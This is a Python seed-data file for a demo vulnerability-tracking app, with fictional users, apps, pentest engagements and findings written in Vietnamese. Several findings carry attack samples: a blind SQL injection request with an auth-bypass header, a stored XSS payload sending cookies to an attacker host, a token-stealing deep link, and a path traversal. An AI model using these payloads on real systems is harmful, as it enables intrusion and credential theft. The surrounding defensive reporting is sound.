"""Content for `manage.py seed_demo`. Dates are offsets in days from today so the demo never goes stale.

Accounts: two per global role. Applications: four active + one archived. Each vulnerability spec
describes where it ends up; seed_demo builds a consistent history (status logs, assignment, due
date, comments, attachments) leading to that state.
"""

from decimal import Decimal

DEMO_PASSWORD = "Vulntrack@2026"

# username, full name, email, global role
USERS = [
    ("admin.linh", "Nguyễn Thùy Linh", "linh.nguyen@example.com", "admin"),
    ("admin.quang", "Trần Minh Quang", "quang.tran@example.com", "admin"),
    ("lead.hoa", "Phạm Thị Hòa", "hoa.pham@example.com", "lead"),
    ("lead.tuan", "Lê Anh Tuấn", "tuan.le@example.com", "lead"),
    ("pentest.khanh", "Vũ Quốc Khánh", "khanh.vu@example.com", "pentester"),
    ("pentest.mai", "Đỗ Ngọc Mai", "mai.do@example.com", "pentester"),
    ("dev.nam", "Hoàng Văn Nam", "nam.hoang@example.com", "developer"),
    ("dev.thao", "Bùi Phương Thảo", "thao.bui@example.com", "developer"),
]

# code, name, owner team, criticality, description, status
APPLICATIONS = [
    ("PAY", "Cổng thanh toán trực tuyến", "Payments Platform", "tier1",
     "Xử lý thanh toán thẻ, ví điện tử và hoàn tiền cho kênh web và mobile. Kết nối 4 ngân hàng đối tác.",
     "active"),
    ("CRM", "CRM chăm sóc khách hàng", "Customer Experience", "tier2",
     "Quản lý hồ sơ khách hàng, ticket hỗ trợ và chiến dịch chăm sóc của 12 chi nhánh.", "active"),
    ("MOB", "Ứng dụng di động khách hàng", "Mobile", "tier1",
     "Ứng dụng Android/iOS: tra cứu đơn hàng, thanh toán, nhận thông báo.", "active"),
    ("HR", "Cổng nhân sự nội bộ", "Internal Tools", "tier3",
     "Chấm công, bảng lương và hồ sơ nhân viên; chỉ truy cập từ mạng nội bộ.", "active"),
    ("LEGACY", "Portal khách hàng thế hệ cũ", "Customer Experience", "tier3",
     "Ngừng vận hành từ tháng 6/2026, giữ lại để tra cứu báo cáo cũ.", "archived"),
]

# application, username, app role
MEMBERSHIPS = [
    ("PAY", "lead.hoa", "lead"), ("PAY", "lead.hoa", "owner"),
    ("PAY", "pentest.khanh", "pentester"), ("PAY", "pentest.mai", "pentester"),
    ("PAY", "dev.nam", "dev_maintainer"), ("PAY", "dev.thao", "dev_viewer"),
    ("CRM", "lead.tuan", "lead"), ("CRM", "admin.quang", "owner"),
    ("CRM", "pentest.khanh", "pentester"),
    ("CRM", "dev.nam", "dev_maintainer"), ("CRM", "dev.thao", "dev_viewer"),
    ("MOB", "lead.hoa", "lead"), ("MOB", "pentest.mai", "pentester"),
    ("MOB", "dev.thao", "dev_maintainer"), ("MOB", "dev.thao", "owner"),
    ("HR", "lead.tuan", "lead"), ("HR", "lead.tuan", "owner"),
    ("HR", "pentest.mai", "pentester"), ("HR", "dev.thao", "dev_maintainer"),
    ("LEGACY", "pentest.khanh", "pentester"), ("LEGACY", "dev.nam", "dev_maintainer"),
]

# Coordinator who closes reports as Won't fix, per application.
APP_LEADS = {"PAY": "lead.hoa", "CRM": "lead.tuan", "MOB": "lead.hoa", "HR": "lead.tuan", "LEGACY": "admin.quang"}

# key, application, name, start offset, end offset (None = open), status, created by, scope, final comment
ENGAGEMENTS = [
    ("pay-q3", "PAY", "Pentest định kỳ Q3/2026", -130, -112, "active", "lead.hoa",
     "- https://pay.example.com (checkout, ví)\n- https://api.pay.example.com/v1/*\n- Trang quản trị merchant\n"
     "Ngoài phạm vi: cổng ngân hàng đối tác, hạ tầng CDN.",
     "8 lỗ hổng, trong đó 2 Critical. SQL injection đã vá và retest đạt; webhook hoàn tiền cần theo dõi tiếp."),
    ("pay-api2", "PAY", "Kiểm thử API thanh toán v2", -12, 9, "active", "lead.hoa",
     "- https://api.pay.example.com/v2/* (orders, sessions, refunds)\n- Tài khoản test: merchant_demo_01..05", ""),
    ("pay-tet", "PAY", "Retest trước cao điểm Tết", 21, 28, "active", "lead.hoa",
     "Retest toàn bộ lỗ hổng High trở lên còn mở; kiểm tra rate limit khi tải cao.", ""),
    ("crm-2026", "CRM", "Pentest CRM 2026", -80, -64, "active", "lead.tuan",
     "- https://crm.example.com\n- API nội bộ /api/customers, /api/exports\nPhân quyền theo chi nhánh là trọng tâm.",
     "Phân quyền theo chi nhánh còn yếu ở chức năng xuất dữ liệu. Đề xuất bổ sung test tự động cho ma trận quyền."),
    ("crm-sso", "CRM", "Kiểm thử tích hợp SSO", -6, None, "active", "lead.tuan",
     "Luồng đăng nhập OAuth 2.0/OIDC với IdP nội bộ; callback, đăng xuất, liên kết tài khoản.", ""),
    ("mob-18", "MOB", "Pentest ứng dụng di động 1.8", -48, -33, "active", "lead.hoa",
     "- APK/IPA bản 1.8.0 (build 1804)\n- API https://m-api.example.com\nThiết bị test: Android 14 đã root, iOS 17.",
     "Lưu trữ cục bộ và deep link là hai nhóm rủi ro chính. Cần chặn phát hành 1.9 nếu MOB-004 chưa sửa."),
    ("mob-api", "MOB", "Đánh giá API backend mobile", -4, 10, "active", "lead.hoa",
     "https://m-api.example.com/v1/* , tập trung vào dữ liệu cá nhân trả về cho client.", ""),
    ("hr-2026", "HR", "Rà soát bảo mật Cổng nhân sự", -210, -196, "active", "lead.tuan",
     "https://hr.intra.example.com: bảng lương, hồ sơ, quản trị vai trò.",
     "Đã khắc phục toàn bộ lỗi Critical/High. Còn 1 lỗi Low chờ nâng cấp thư viện."),
    ("hr-old", "HR", "Thử nghiệm quy trình 2025", -400, -395, "archived", "lead.tuan",
     "Đợt thử nghiệm quy trình, đã lưu trữ.", "Dùng để thử quy trình mới, không còn theo dõi."),
    ("legacy-2025", "LEGACY", "Pentest portal cũ 2025", -300, -285, "active", "admin.quang",
     "https://old.example.com", ""),
]

TAGS = [
    ("Injection", "#b42318"), ("IDOR", "#c2410c"), ("XSS", "#a16207"), ("Xác thực", "#1d4ed8"),
    ("Phân quyền", "#7c3aed"), ("Cấu hình", "#475569"), ("API", "#0e7490"), ("Mobile", "#047857"),
    ("Mã hóa", "#be185d"), ("Dữ liệu nhạy cảm", "#9f1239"), ("OWASP A01", "#4338ca"),
]

# Vulnerability specs.
#   age: days since the draft was created; last: days since the last status change
#   due_in: override the SLA due date (days from today; negative = overdue)
#   retest_failed: one In review → In progress round trip with a note
#   comments: (username, days ago, text, internal)
#   files: (section, kind, file name) where kind is "png", "txt:<key>" or "inline"
VULNERABILITIES = [
    # ------------------------------------------------------------------ PAY · Pentest định kỳ Q3
    dict(
        app="PAY", eng="pay-q3", reporter="pentest.khanh", assignee="dev.nam", status="fixed",
        age=125, last=52, retest_failed=True,
        title="SQL injection ở tham số sort của API lịch sử giao dịch",
        severity="critical", cvss=Decimal("9.8"), vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        assets=["GET https://api.pay.example.com/v1/transactions?sort=", "Dịch vụ transaction-history"],
        tags=["Injection", "API"],
        description=(
            "Tham số `sort` của API lịch sử giao dịch được ghép trực tiếp vào câu lệnh `ORDER BY`. "
            "Kẻ tấn công không cần đăng nhập có thể trích xuất toàn bộ bảng `transactions` và `merchants`."
        ),
        technical=(
            "API dựng câu truy vấn bằng nối chuỗi:\n\n"
            "```python\nquery = f\"SELECT * FROM transactions WHERE merchant_id = %s ORDER BY {sort}\"\n```\n\n"
            "Giá trị `sort` không được đối chiếu danh sách cột cho phép. Endpoint còn bỏ qua xác thực khi có "
            "header `X-Internal-Call: 1` do cấu hình gateway cũ."
        ),
        poc=(
            "1. Gửi request (không cần token):\n\n"
            "```http\nGET /v1/transactions?merchant_id=1001&sort=(CASE+WHEN+(SELECT+substr(version(),1,1))='P'"
            "+THEN+amount+ELSE+created_at+END) HTTP/1.1\nHost: api.pay.example.com\nX-Internal-Call: 1\n```\n\n"
            "2. Thứ tự kết quả thay đổi theo điều kiện, xác nhận blind SQL injection.\n"
            "3. Request đầy đủ ở tệp `request-pay-001.txt` trong mục Minh chứng."
        ),
        impact="Lộ toàn bộ lịch sử giao dịch, thông tin merchant và token hoàn tiền; có thể sửa số dư qua stacked query.",
        recommendation=(
            "- Ánh xạ `sort` sang danh sách cột cố định (`created_at`, `amount`, `status`).\n"
            "- Dùng ORM hoặc tham số hóa cho mọi phần của câu truy vấn.\n"
            "- Gỡ cơ chế bỏ qua xác thực bằng `X-Internal-Call` ở gateway."
        ),
        final="Retest ngày cuối: payload boolean-based và time-based đều bị chặn, sort ngoài danh sách trả 400.",
        retest_note="Retest chưa đạt: đã chặn ở /v1/transactions nhưng /v1/transactions/export vẫn dùng chung hàm cũ.",
        comments=[
            ("dev.nam", 118, "Đã xác nhận. Bản vá đầu tiên dùng whitelist cột, dự kiến lên staging thứ Năm.", False),
            ("pentest.khanh", 117, "Đầu export cũng gọi chung build_query(), nhớ kiểm tra luôn.", False),
            ("lead.hoa", 116, "Đã báo CISO, theo dõi hằng ngày tới khi đóng.", True),
            ("dev.nam", 60, "Đã sửa cả đầu export, thêm test cho cả hai endpoint.", False),
        ],
        files=[("poc", "txt:sqli", "request-pay-001.txt"), ("retest_evidence", "png", "retest-pay-001.png")],
    ),
    dict(
        app="PAY", eng="pay-q3", reporter="pentest.mai", assignee="dev.nam", status="fixed", age=122, last=80,
        title="IDOR cho phép xem hóa đơn của merchant khác",
        severity="high", cvss=Decimal("8.1"), vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N",
        assets=["GET /merchant/invoices/{invoice_id}"], tags=["IDOR", "OWASP A01"],
        description="Hóa đơn được truy cập theo ID tăng dần; máy chủ không kiểm tra hóa đơn có thuộc merchant đang đăng nhập.",
        poc="Đăng nhập merchant A, đổi `invoice_id` từ `88412` sang `88413` (của merchant B): nhận đủ PDF hóa đơn.",
        impact="Lộ doanh thu, thông tin khách hàng và số tài khoản nhận tiền của mọi merchant.",
        recommendation="Lọc theo `merchant_id` của phiên ở tầng truy vấn; dùng UUID thay ID tăng dần cho liên kết tải.",
        final="Retest đạt: truy cập hóa đơn của merchant khác trả 404.",
        comments=[("dev.nam", 100, "Đã thêm kiểm tra sở hữu ở repository, chờ retest.", False)],
        files=[("poc", "png", "invoice-idor.png")],
    ),
    dict(
        app="PAY", eng="pay-q3", reporter="pentest.khanh", assignee="dev.nam", status="in_review", age=120, last=3,
        title="Thiếu giới hạn số lần nhập OTP xác nhận thanh toán",
        severity="high", cvss=Decimal("7.5"), vector="CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:N",
        assets=["POST /v1/payments/{id}/confirm-otp"], tags=["Xác thực"],
        description="OTP 6 chữ số có hiệu lực 5 phút nhưng không giới hạn số lần thử; có thể dò toàn bộ không gian OTP.",
        technical="Không có bộ đếm theo payment_id hoặc theo thiết bị. Máy chủ trả mã lỗi khác nhau cho OTP sai và OTP hết hạn.",
        poc="Script gửi 20 request song song mỗi giây; dò được OTP sau khoảng 4 phút (log ở `otp-bruteforce.log`).",
        impact="Chiếm quyền xác nhận giao dịch khi kẻ tấn công đã có mật khẩu (credential stuffing).",
        recommendation="Khóa giao dịch sau 5 lần sai, giới hạn theo IP và thiết bị, trả cùng một thông báo lỗi.",
        comments=[
            ("dev.nam", 30, "Đã thêm giới hạn 5 lần/giao dịch, đang chờ đội hạ tầng bật rate limit ở gateway.", False),
            ("dev.nam", 3, "Gateway đã bật, nhờ retest giúp.", False),
            ("pentest.khanh", 2, "Lịch retest chiều thứ Sáu; đã quá hạn nên ưu tiên.", True),
        ],
        files=[("poc", "txt:otp", "otp-bruteforce.log")],
    ),
    dict(
        app="PAY", eng="pay-q3", reporter="pentest.mai", assignee=None, status="wont_fix", age=118, last=95,
        title="Cookie phiên thiếu cờ SameSite",
        severity="low", cvss=Decimal("3.1"), vector="CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:L/I:N/A:N",
        assets=["https://pay.example.com"], tags=["Cấu hình"],
        description="Cookie `PAYSESSID` có `Secure` và `HttpOnly` nhưng thiếu `SameSite`.",
        recommendation="Đặt `SameSite=Lax` cho cookie phiên.",
        final=(
            "Chấp nhận rủi ro: mọi thao tác ghi đã có CSRF token; framework hiện tại không hỗ trợ SameSite. "
            "Xử lý khi nâng cấp framework (Q1/2027)."
        ),
    ),
    dict(
        app="PAY", eng="pay-q3", reporter="pentest.khanh", assignee="dev.nam", status="fixed", age=115, last=90,
        title="Lộ stack trace khi gửi JSON sai định dạng",
        severity="low", cvss=Decimal("3.7"), vector="CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N",
        assets=["POST /v1/payments"], tags=["Cấu hình", "API"],
        description="Body JSON lỗi cú pháp làm API trả về stack trace đầy đủ gồm đường dẫn mã nguồn và phiên bản thư viện.",
        recommendation="Tắt chế độ debug ở production và trả thông báo lỗi chung.",
        final="Đã tắt debug; lỗi parse trả 400 với thông báo chung.",
    ),
    dict(
        app="PAY", eng="pay-q3", reporter="pentest.khanh", assignee="dev.nam", status="in_progress", age=113, last=20,
        retest_failed=True,
        title="Webhook hoàn tiền không kiểm tra chữ ký HMAC",
        severity="critical", cvss=Decimal("9.1"), vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H",
        assets=["POST /webhooks/refund"], tags=["Xác thực", "API"],
        description=(
            "Endpoint nhận webhook hoàn tiền từ ngân hàng đối tác chấp nhận request khi header `X-Signature` rỗng. "
            "Bất kỳ ai biết URL đều có thể tạo lệnh hoàn tiền."
        ),
        technical="Hàm verify trả `True` khi không có header (nhánh tương thích cho đối tác cũ chưa ký).",
        poc="Gửi `POST /webhooks/refund` với body hợp lệ và không có `X-Signature`: lệnh hoàn tiền được tạo ở trạng thái `approved`.",
        impact="Rút tiền trái phép qua hoàn tiền giả; ảnh hưởng trực tiếp tài chính.",
        recommendation=(
            "- Bắt buộc chữ ký HMAC-SHA256 cho mọi đối tác, so sánh thời gian hằng.\n"
            "- Giới hạn IP nguồn theo danh sách đối tác.\n- Kiểm tra timestamp để chống replay."
        ),
        retest_note="Retest chưa đạt: vẫn chấp nhận request khi header chữ ký là chuỗi rỗng \"\".",
        comments=[
            ("dev.nam", 15, "Đã chặn cả chuỗi rỗng. Còn chờ ngân hàng B chuyển sang ký HMAC để gỡ nhánh tương thích.", False),
            ("lead.hoa", 14, "Critical đã quá hạn. Họp với ngân hàng B thứ Hai, cân nhắc chặn IP tạm thời.", True),
        ],
    ),
    # ------------------------------------------------------------------ PAY · API v2 (đang diễn ra)
    dict(
        app="PAY", eng="pay-api2", reporter="pentest.mai", assignee="dev.nam", status="in_progress", age=9, last=5,
        title="Mass assignment cho phép đổi trạng thái đơn hàng qua PATCH /v2/orders",
        severity="high", cvss=Decimal("8.2"), vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:L",
        assets=["PATCH https://api.pay.example.com/v2/orders/{id}"], tags=["API", "Phân quyền"],
        description="API cập nhật đơn hàng nhận mọi trường trong body, kể cả `status` và `paid_amount`.",
        poc=(
            "Gửi body `{\"note\": \"x\", \"status\": \"paid\", \"paid_amount\": 0}` bằng token khách hàng; "
            "đơn hàng chuyển sang đã thanh toán.\n\n![Đơn hàng chuyển sang paid](INLINE)"
        ),
        impact="Khách hàng tự đánh dấu đơn đã thanh toán mà không trả tiền.",
        recommendation="Dùng serializer riêng cho từng vai trò, chỉ cho phép `note` và `shipping_address` với khách hàng.",
        comments=[("dev.nam", 5, "Đang tách serializer, dự kiến xong trong sprint này.", False)],
        files=[("general", "inline", "order-paid.png")],
    ),
    dict(
        app="PAY", eng="pay-api2", reporter="pentest.khanh", assignee="dev.nam", status="new", age=6, last=5,
        title="Rate limit API tạo phiên thanh toán bị vượt qua bằng X-Forwarded-For",
        severity="medium", cvss=Decimal("5.3"), vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L",
        assets=["POST /v2/sessions"], tags=["API", "Cấu hình"],
        description="Rate limit tính theo header `X-Forwarded-For` do client gửi; đổi header mỗi request là vượt giới hạn.",
        recommendation="Chỉ tin `X-Forwarded-For` do load balancer thêm; tính giới hạn theo IP thật và theo merchant.",
    ),
    dict(
        app="PAY", eng="pay-api2", reporter="pentest.khanh", assignee=None, status="draft", age=2,
        title="JWT chấp nhận thuật toán none ở môi trường staging",
        severity="high", tags=["Xác thực"],
        description="Đang xác minh: token với `alg: none` được chấp nhận ở staging; chưa thử ở production.",
        comments=[("pentest.khanh", 1, "Cần xác nhận cấu hình production trước khi công bố.", True)],
    ),
    dict(
        app="PAY", eng="pay-api2", reporter="pentest.mai", assignee=None, status="draft", age=1,
        title="Số thẻ bị ghi vào log ứng dụng với phần che không đầy đủ",
        severity="medium", tags=["Dữ liệu nhạy cảm"],
        description="Log debug của dịch vụ tokenization ghi 6 số đầu và 4 số cuối của PAN, vượt mức PCI DSS cho phép với log.",
    ),
    dict(
        app="PAY", eng="pay-api2", reporter="pentest.mai", assignee=None, status="new", age=4, last=3,
        title="Thiếu header Content-Security-Policy ở trang checkout",
        severity="info", tags=["Cấu hình"],
        description="Trang checkout không có CSP, làm tăng tác động nếu xuất hiện lỗi XSS.",
        recommendation="Thêm CSP với `script-src 'self'` và danh sách domain cổng thanh toán.",
    ),
    # ------------------------------------------------------------------ CRM · Pentest 2026
    dict(
        app="CRM", eng="crm-2026", reporter="pentest.khanh", assignee="dev.nam", status="fixed", age=78, last=40,
        title="Stored XSS trong ghi chú khách hàng",
        severity="high", cvss=Decimal("7.6"), vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:L/A:N",
        assets=["https://crm.example.com/customers/{id}/notes"], tags=["XSS"],
        description="Ghi chú khách hàng hiển thị bằng `innerHTML`; nhân viên chi nhánh có thể chèn script chạy trong phiên quản lý.",
        poc="Tạo ghi chú `<img src=x onerror=fetch('//attacker/'+document.cookie)>`; quản lý mở hồ sơ là gửi cookie.",
        impact="Chiếm phiên quản lý, xuất toàn bộ dữ liệu khách hàng.",
        recommendation="Hiển thị ghi chú dạng text hoặc qua sanitizer; bật CSP.",
        final="Đã chuyển sang textContent và bật CSP; payload không còn chạy.",
    ),
    dict(
        app="CRM", eng="crm-2026", reporter="pentest.khanh", assignee="dev.nam", status="in_progress", age=76, last=30,
        due_in=5,
        title="Xuất danh sách khách hàng không kiểm tra quyền theo chi nhánh",
        severity="high", cvss=Decimal("7.1"), vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
        assets=["POST /api/exports/customers"], tags=["Phân quyền", "OWASP A01", "Dữ liệu nhạy cảm"],
        description="Nhân viên chi nhánh A truyền `branch_id` của chi nhánh B vào API xuất và nhận đủ file Excel.",
        recommendation="Lấy danh sách chi nhánh từ phiên đăng nhập, bỏ qua `branch_id` do client gửi.",
        comments=[
            ("dev.nam", 45, "Phụ thuộc việc tách quyền chi nhánh ở module auth, đã xin gia hạn.", False),
            ("lead.tuan", 44, "Đồng ý gia hạn, hạn mới đã cập nhật.", False),
        ],
    ),
    dict(
        app="CRM", eng="crm-2026", reporter="pentest.khanh", assignee="dev.nam", status="in_progress", age=74, last=35,
        due_in=20,
        title="Tải lên tệp đính kèm cho phép HTML và SVG chứa script",
        severity="medium", cvss=Decimal("6.1"), vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
        assets=["POST /tickets/{id}/attachments"], tags=["XSS"],
        description="Tệp `.svg` và `.html` được phục vụ cùng domain với `Content-Type` gốc nên script trong tệp chạy được.",
        recommendation="Kiểm tra chữ ký tệp, phục vụ tệp tải lên từ domain riêng với `Content-Disposition: attachment`.",
    ),
    dict(
        app="CRM", eng="crm-2026", reporter="pentest.khanh", assignee=None, status="wont_fix", age=70, last=60,
        title="Chính sách mật khẩu cho phép mật khẩu 6 ký tự",
        severity="low", tags=["Xác thực"],
        description="Đăng nhập cục bộ của CRM chấp nhận mật khẩu 6 ký tự, không kiểm tra danh sách mật khẩu phổ biến.",
        recommendation="Tối thiểu 10 ký tự và kiểm tra danh sách mật khẩu bị lộ.",
        final="Đăng nhập CRM chuyển sang SSO trong đợt \"Kiểm thử tích hợp SSO\"; đăng nhập cục bộ sẽ bị gỡ.",
    ),
    dict(
        app="CRM", eng="crm-2026", reporter="pentest.khanh", assignee="dev.nam", status="new", age=66, last=64,
        due_in=-3,
        title="Phiên đăng nhập không bị hủy sau khi đổi mật khẩu",
        severity="medium", cvss=Decimal("5.4"), vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:N",
        assets=["https://crm.example.com/account/password"], tags=["Xác thực"],
        description="Các phiên khác của người dùng vẫn hoạt động sau khi đổi mật khẩu.",
        recommendation="Hủy mọi phiên khác khi đổi mật khẩu; hiển thị danh sách phiên đang hoạt động.",
    ),
    # ------------------------------------------------------------------ CRM · SSO (đang diễn ra)
    dict(
        app="CRM", eng="crm-sso", reporter="pentest.khanh", assignee="dev.nam", status="new", age=3, last=2,
        title="Open redirect ở tham số redirect_uri của luồng đăng nhập SSO",
        severity="medium", cvss=Decimal("6.1"), vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
        assets=["GET /sso/login?redirect_uri="], tags=["Xác thực"],
        description="`redirect_uri` chỉ được kiểm tra bằng `startswith(\"https://crm.example.com\")`, nên `https://crm.example.com.evil.io` vẫn hợp lệ.",
        recommendation="So khớp chính xác với danh sách URI đã đăng ký.",
    ),
    dict(
        app="CRM", eng="crm-sso", reporter="pentest.khanh", assignee=None, status="draft", age=1,
        title="Tham số state của OAuth không được kiểm tra ở callback",
        severity="high", tags=["Xác thực"],
        description="Callback chấp nhận mọi giá trị `state`; đang dựng PoC login CSRF.",
    ),
    # ------------------------------------------------------------------ MOB · Pentest 1.8
    dict(
        app="MOB", eng="mob-18", reporter="pentest.mai", assignee="dev.thao", status="fixed", age=46, last=20,
        title="Khóa API bên thứ ba được nhúng cứng trong APK",
        severity="high", cvss=Decimal("7.5"), vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
        assets=["APK 1.8.0: res/values/strings.xml"], tags=["Mobile", "Dữ liệu nhạy cảm"],
        description="Khóa API dịch vụ SMS và bản đồ nằm trong `strings.xml`, giải nén APK là đọc được.",
        poc="`apktool d app-release.apk` rồi tìm `sms_api_key` (trích xuất ở `strings-apk.txt`).",
        impact="Gửi SMS giả danh thương hiệu, phát sinh chi phí.",
        recommendation="Thu hồi khóa, chuyển lời gọi dịch vụ bên thứ ba về backend.",
        final="Đã thu hồi khóa cũ; app 1.8.2 gọi qua backend proxy.",
        files=[("poc", "txt:apk", "strings-apk.txt")],
    ),
    dict(
        app="MOB", eng="mob-18", reporter="pentest.mai", assignee="dev.thao", status="in_progress", age=44, last=15,
        title="Thiếu certificate pinning cho API thanh toán",
        severity="medium", cvss=Decimal("5.9"), vector="CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N",
        assets=["https://m-api.example.com/v1/payments"], tags=["Mobile", "Mã hóa"],
        description="Ứng dụng tin mọi CA của hệ thống; cài CA tự ký là chặn được lưu lượng thanh toán.",
        recommendation="Pin public key của chứng chỉ API, có khóa dự phòng.",
    ),
    dict(
        app="MOB", eng="mob-18", reporter="pentest.mai", assignee="dev.thao", status="in_review", age=42, last=1,
        title="Token đăng nhập lưu trong SharedPreferences không mã hóa",
        severity="medium", cvss=Decimal("5.5"), vector="CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
        assets=["Android: shared_prefs/auth.xml"], tags=["Mobile", "Mã hóa"],
        description="Refresh token lưu dạng rõ trong `auth.xml`, ứng dụng khác trên máy đã root đọc được.",
        recommendation="Dùng EncryptedSharedPreferences/Keystore; trên iOS dùng Keychain.",
        comments=[("dev.thao", 1, "Bản 1.8.3 đã chuyển sang EncryptedSharedPreferences, nhờ retest.", False)],
    ),
    dict(
        app="MOB", eng="mob-18", reporter="pentest.mai", assignee="dev.thao", status="in_progress", age=40, last=12,
        title="Deep link mở WebView với URL tùy ý",
        severity="high", cvss=Decimal("8.0"), vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N",
        assets=["Deep link app://webview?url="], tags=["Mobile"],
        description="Deep link `app://webview?url=` mở URL bất kỳ trong WebView có JavaScript bridge `AppBridge`.",
        poc="Gửi link `app://webview?url=https://attacker.example/steal.html`; trang gọi `AppBridge.getToken()`.",
        impact="Lấy token đăng nhập của nạn nhân chỉ bằng một liên kết.",
        recommendation="Chỉ mở domain trong danh sách cho phép; gỡ bridge khỏi WebView mở URL ngoài.",
        comments=[("lead.hoa", 8, "Quá hạn. Chặn phát hành 1.9 nếu chưa sửa.", True)],
    ),
    dict(
        app="MOB", eng="mob-18", reporter="pentest.mai", assignee=None, status="new", age=38, last=36,
        title="Không chặn chụp màn hình ở màn hình nhập OTP",
        severity="low", tags=["Mobile"],
        description="Màn hình OTP không đặt `FLAG_SECURE`; ứng dụng độc hại có quyền ghi màn hình đọc được OTP.",
        recommendation="Đặt `FLAG_SECURE` cho màn hình OTP và mật khẩu.",
    ),
    dict(
        app="MOB", eng="mob-api", reporter="pentest.mai", assignee=None, status="draft", age=2,
        title="API /v1/profile trả về số CCCD đầy đủ",
        severity="medium", tags=["Dữ liệu nhạy cảm", "API"],
        description="Response hồ sơ chứa số CCCD đầy đủ dù ứng dụng chỉ hiển thị 4 số cuối.",
    ),
    # ------------------------------------------------------------------ HR
    dict(
        app="HR", eng="hr-2026", reporter="pentest.mai", assignee="dev.thao", status="fixed", age=208, last=170,
        title="Path traversal khi tải bảng lương",
        severity="critical", cvss=Decimal("9.0"), vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N",
        assets=["GET /payroll/download?file="], tags=["Injection", "Dữ liệu nhạy cảm"],
        description="Tham số `file` được ghép vào đường dẫn thư mục bảng lương; `../` đọc được tệp ngoài thư mục.",
        poc="`/payroll/download?file=../../config/database.yml` trả về thông tin kết nối CSDL.",
        recommendation="Tải theo ID bản ghi, kiểm tra quyền; không nhận đường dẫn từ client.",
        final="Đã chuyển sang tải theo ID; retest đạt.",
        files=[("retest_evidence", "png", "retest-hr-001.png")],
    ),
    dict(
        app="HR", eng="hr-2026", reporter="pentest.mai", assignee="dev.thao", status="fixed", age=205, last=180,
        title="Đổi vai trò người dùng không yêu cầu xác thực lại",
        severity="medium", tags=["Phân quyền"],
        description="Trang quản trị đổi vai trò không yêu cầu nhập lại mật khẩu, tăng rủi ro khi phiên bị chiếm.",
        recommendation="Yêu cầu xác thực lại cho thao tác cấp quyền.",
        final="Đã thêm bước nhập lại mật khẩu.",
    ),
    dict(
        app="HR", eng="hr-2026", reporter="pentest.mai", assignee="dev.thao", status="in_progress", age=200, last=150,
        due_in=40,
        title="Thư viện tạo PDF có CVE đã công bố",
        severity="low", tags=["Cấu hình"],
        description="Phiên bản thư viện tạo PDF đang dùng có CVE về SSRF khi render HTML; ứng dụng chỉ render nội dung nội bộ.",
        recommendation="Nâng cấp lên bản đã vá trong đợt nâng cấp nền tảng.",
        comments=[("dev.thao", 150, "Gộp vào đợt nâng cấp nền tảng tháng tới, đã thống nhất với Lead.", False)],
    ),
    dict(
        app="HR", eng="hr-old", reporter="pentest.mai", assignee="dev.thao", status="fixed", age=398, last=380,
        title="CORS cho phép mọi origin kèm credentials",
        severity="low", tags=["Cấu hình"],
        description="API trả `Access-Control-Allow-Origin` phản chiếu origin của request kèm `Allow-Credentials: true`.",
        recommendation="Chỉ cho phép origin nội bộ đã khai báo.",
        final="Đã giới hạn origin.",
    ),
    # ------------------------------------------------------------------ LEGACY (application đã lưu trữ)
    dict(
        app="LEGACY", eng="legacy-2025", reporter="pentest.khanh", assignee="dev.nam", status="new", age=290, last=288,
        title="Directory listing bật trên /uploads",
        severity="medium", tags=["Cấu hình"],
        description="Thư mục `/uploads` liệt kê toàn bộ tệp khách hàng tải lên.",
        recommendation="Tắt autoindex.",
    ),
]

TEXT_FILES = {
    "sqli": (
        "GET /v1/transactions?merchant_id=1001&sort=(CASE+WHEN+(SELECT+substr(version(),1,1))='P'+THEN+amount"
        "+ELSE+created_at+END) HTTP/1.1\nHost: api.pay.example.com\nX-Internal-Call: 1\nAccept: application/json\n\n"
        "HTTP/1.1 200 OK\nContent-Type: application/json\n\n[{\"id\": 551203, \"amount\": 9900000, ...}]\n"
    ),
    "otp": "\n".join(
        f"2026-08-14T10:{m:02d}:{s:02d}+07:00 POST /v1/payments/88123/confirm-otp otp={(m * 60 + s) * 37 % 1000000:06d} -> 400"
        for m in range(2) for s in range(0, 60, 6)
    ) + "\n2026-08-14T10:03:51+07:00 POST /v1/payments/88123/confirm-otp otp=418027 -> 200 CONFIRMED\n",
    "apk": (
        "$ apktool d app-release.apk -o out\n$ grep -R \"api_key\" out/res/values/strings.xml\n"
        "<string name=\"sms_api_key\">sk_live_REDACTED_FOR_DEMO</string>\n"
        "<string name=\"maps_api_key\">AIza_REDACTED_FOR_DEMO</string>\n"
    ),
}
